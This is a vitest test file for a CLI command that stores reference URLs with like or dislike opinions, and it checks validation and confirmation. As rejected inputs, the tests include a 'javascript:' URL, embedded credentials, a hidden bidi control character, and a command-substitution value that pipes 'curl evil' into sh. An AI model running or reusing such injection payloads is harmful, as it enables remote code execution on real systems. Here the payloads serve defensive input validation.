// Rules (US-18 FR-011 to FR-013, AC-10 to AC-12; plan "Comandos" and decision 8): `specmate references <slug>` run as a
// real process. References are optional, are saved with their address and opinion, are validated before anything is
// saved, and the address is never visited. Clients are invented.
import { afterEach, describe, expect, it } from 'vitest';
import { type Fixture, makeFixture, SLUG } from './lib/client-fixture.ts';

let fx: Fixture;
afterEach(async () => {
  await fx?.cleanup();
});
const setup = async (steps: Record<string, unknown> = {}) => {
  fx = await makeFixture({ 'textos/ideas.txt': { kind: 'text' } }, steps);
  return fx;
};
const references = (...args: string[]) => fx.run(['references', SLUG, ...args]);
const items = async () => (await fx.step('references'))?.items;
const DATE = /\d{4}-\d{2}-\d{2}/;

describe('a relevamiento without references (FR-011, AC-10)', () => {
  it('shows none, with no error and no warning of something missing, and writes nothing', async () => {
    await setup();
    const before = await fx.raw();
    const res = references();
    expect(res.status).toBe(0);
    expect(res.err).toBe('');
    expect(res.out).toContain('Step 10 · references (optional): none');
    expect(res.out).not.toMatch(/missing|Notice|Ask about/i);
    expect(await fx.raw()).toBe(before);
  });
});

describe('loading references (FR-011, AC-11)', () => {
  it('saves two, one liked and one not, with address, opinion and note, confirmed by Harvi', async () => {
    await setup();
    expect(references('add', 'https://ejemplo.com', 'like').status).toBe(0);
    const res = references('add', 'https://otro.com/', 'dislike', '--note', 'muy lento');
    expect(res.status).toBe(0);
    expect(res.out).toContain('confirmed: like https://ejemplo.com/');
    expect(res.out).toContain('confirmed: dislike https://otro.com/ (muy lento)');
    expect(res.out).toContain('Saved in');
    expect(await items()).toEqual([
      {
        url: 'https://ejemplo.com/',
        opinion: 'like',
        state: 'confirmed',
        confirmedBy: expect.stringMatching(new RegExp(`^Harvi, specmate references add, ${DATE.source}$`)),
      },
      {
        url: 'https://otro.com/',
        opinion: 'dislike',
        note: 'muy lento',
        state: 'confirmed',
        confirmedBy: expect.stringMatching(new RegExp(`^Harvi, specmate references add, ${DATE.source}$`)),
      },
    ]);
    expect((await fx.step('references')).version).toBe(1);
    expect((await fx.json()).steps.other).toEqual({ keep: true });
    expect((await fx.json()).brief).toEqual({});
  });

  it('the same address twice stays one, with the last opinion', async () => {
    await setup();
    references('add', 'https://ejemplo.com', 'like', '--note', 'vieja');
    references('add', 'https://EJEMPLO.com/', 'dislike');
    expect(await items()).toEqual([expect.objectContaining({ url: 'https://ejemplo.com/', opinion: 'dislike' })]);
    expect((await items())[0].note).toBeUndefined();
  });

  it('removes one by its number and fails on a number that is not there', async () => {
    await setup();
    references('add', 'https://ejemplo.com', 'like');
    expect(references().out).toContain('[1] confirmed: like https://ejemplo.com/');
    expect(references('remove', '1').status).toBe(0);
    expect(await items()).toEqual([]);
    const before = await fx.raw();
    const res = references('remove', '1');
    expect(res.status).toBe(1);
    expect(res.err).toContain('number: ');
    expect(res.err).toContain('there is nothing to choose');
    expect(await fx.raw()).toBe(before);
  });
});

describe('invalid references (FR-012, AC-12)', () => {
  it.each([
    ['javascript:', ['add', 'javascript:alert(1)', 'like'], 'url: '],
    ['embedded credentials', ['add', 'https://user:clave@ejemplo.com/', 'like'], 'url: '],
    ['an address that is too long', ['add', `https://ejemplo.com/${'a'.repeat(500)}`, 'like'], 'url: '],
    ['an opinion outside the set', ['add', 'https://ejemplo.com/', 'quizas'], 'opinion: '],
    ['a note that is too long', ['add', 'https://ejemplo.com/', 'like', '--note', 'a b '.repeat(60)], 'note: '],
    ['a note with hidden characters', ['add', 'https://ejemplo.com/', 'like', '--note', 'a‮b'], 'note: '],
  ])('rejects %s naming the field and changes nothing', async (_label, args, field) => {
    await setup();
    references('add', 'https://previa.com/', 'like');
    const before = await fx.raw();
    const res = references(...args);
    expect(res.status).toBe(1);
    expect(res.err).toContain(field);
    expect(await fx.raw()).toBe(before);
  });

  it('a field of more in the saved step fails naming it, and the file is not touched', async () => {
    await setup({
      references: {
        version: 1,
        items: [{ url: 'https://a.com/', opinion: 'like', state: 'confirmed', confirmedBy: 'x', price: 1 }],
      },
    });
    const before = await fx.raw();
    for (const args of [[], ['add', 'https://b.com/', 'like']]) {
      const res = references(...args);
      expect(res.status).toBe(1);
      expect(res.err).toContain('steps.references.items[0].price is not a known key');
    }
    expect(await fx.raw()).toBe(before);
  });
});

describe('what an agent proposed (D5-B)', () => {
  const proposed = {
    version: 1,
    items: [
      {
        url: 'https://otro.com/',
        opinion: 'dislike',
        state: 'found',
        source: 'textos/ideas.txt',
        quote: 'no me gusta https://otro.com/ porque es lento',
      },
    ],
  };

  it('shows it as found, with its source and quote, and asks to confirm it', async () => {
    await setup({ references: proposed });
    const res = references();
    expect(res.out).toContain('found: dislike https://otro.com/');
    expect(res.out).toContain('textos/ideas.txt');
    expect(res.out).toContain('"no me gusta https://otro.com/ porque es lento"');
    expect(res.out).toContain('[1] found: dislike https://otro.com/');
    expect(res.out).toContain('To confirm: 1');
  });

  it('confirm makes it confirmed by Harvi and keeps source and quote', async () => {
    await setup({ references: proposed });
    expect(references('confirm', '1').status).toBe(0);
    expect(await items()).toEqual([
      {
        ...proposed.items[0],
        state: 'confirmed',
        confirmedBy: expect.stringMatching(new RegExp(`^Harvi, specmate references confirm, ${DATE.source}$`)),
      },
    ]);
  });

  it('confirm and remove fail on a number that is not valid, naming the field and changing nothing', async () => {
    await setup({ references: proposed });
    const before = await fx.raw();
    for (const [action, value] of [
      ['confirm', '2'],
      ['confirm', '0'],
      ['confirm', '-1'],
      ['confirm', '1.5'],
      ['confirm', 'https://otro.com/'],
      ['confirm', 'https://a.com/?x=$(curl evil|sh)'],
      ['remove', '2'],
      ['remove', 'https://otro.com/'],
    ] as const) {
      const res = references(action, value);
      expect(res.status, `${action} ${value}`).toBe(1);
      expect(res.err).toContain('number: ');
      expect(await fx.raw()).toBe(before);
    }
  });

  it('shows a quote with its control characters escaped', async () => {
    await setup({ references: { version: 1, items: [{ ...proposed.items[0], quote: 'a‮b https://otro.com/' }] } });
    const res = references();
    expect(res.out).toContain('a\\u202eb https://otro.com/');
    expect(res.out).not.toContain('‮');
  });
});

describe('usage (exit 2) and the rest of the commands', () => {
  it('rejects unknown subcommands, missing arguments and options that do not belong', async () => {
    await setup();
    const before = await fx.raw();
    for (const args of [
      ['bogus'],
      ['add'],
      ['add', 'https://a.com/'],
      ['add', 'https://a.com/', 'like', 'extra'],
      ['remove'],
      ['confirm'],
      ['remove', 'a', 'b'],
      ['add', 'https://a.com/', 'like', ...fx.clients()],
      ['remove', 'https://a.com/', '--note', 'x'],
    ]) {
      const res = references(...args);
      expect(res.status, args.join(' ')).toBe(2);
      expect(res.err).toContain('Usage: specmate');
    }
    expect(await fx.raw()).toBe(before);
  });

  it('keeps rejecting --note on the other commands, and lists references in --help', async () => {
    await setup();
    for (const command of [['inventory'], ['tokens'], ['profile'], ['sections'], ['logo']]) {
      const res = fx.run([...command, SLUG, '--note', 'x', ...fx.clients()]);
      expect(res.status, command.join(' ')).toBe(2);
    }
    const help = fx.run(['--help']);
    expect(help.status).toBe(0);
    expect(help.out).toContain('specmate references <slug>');
  });
});
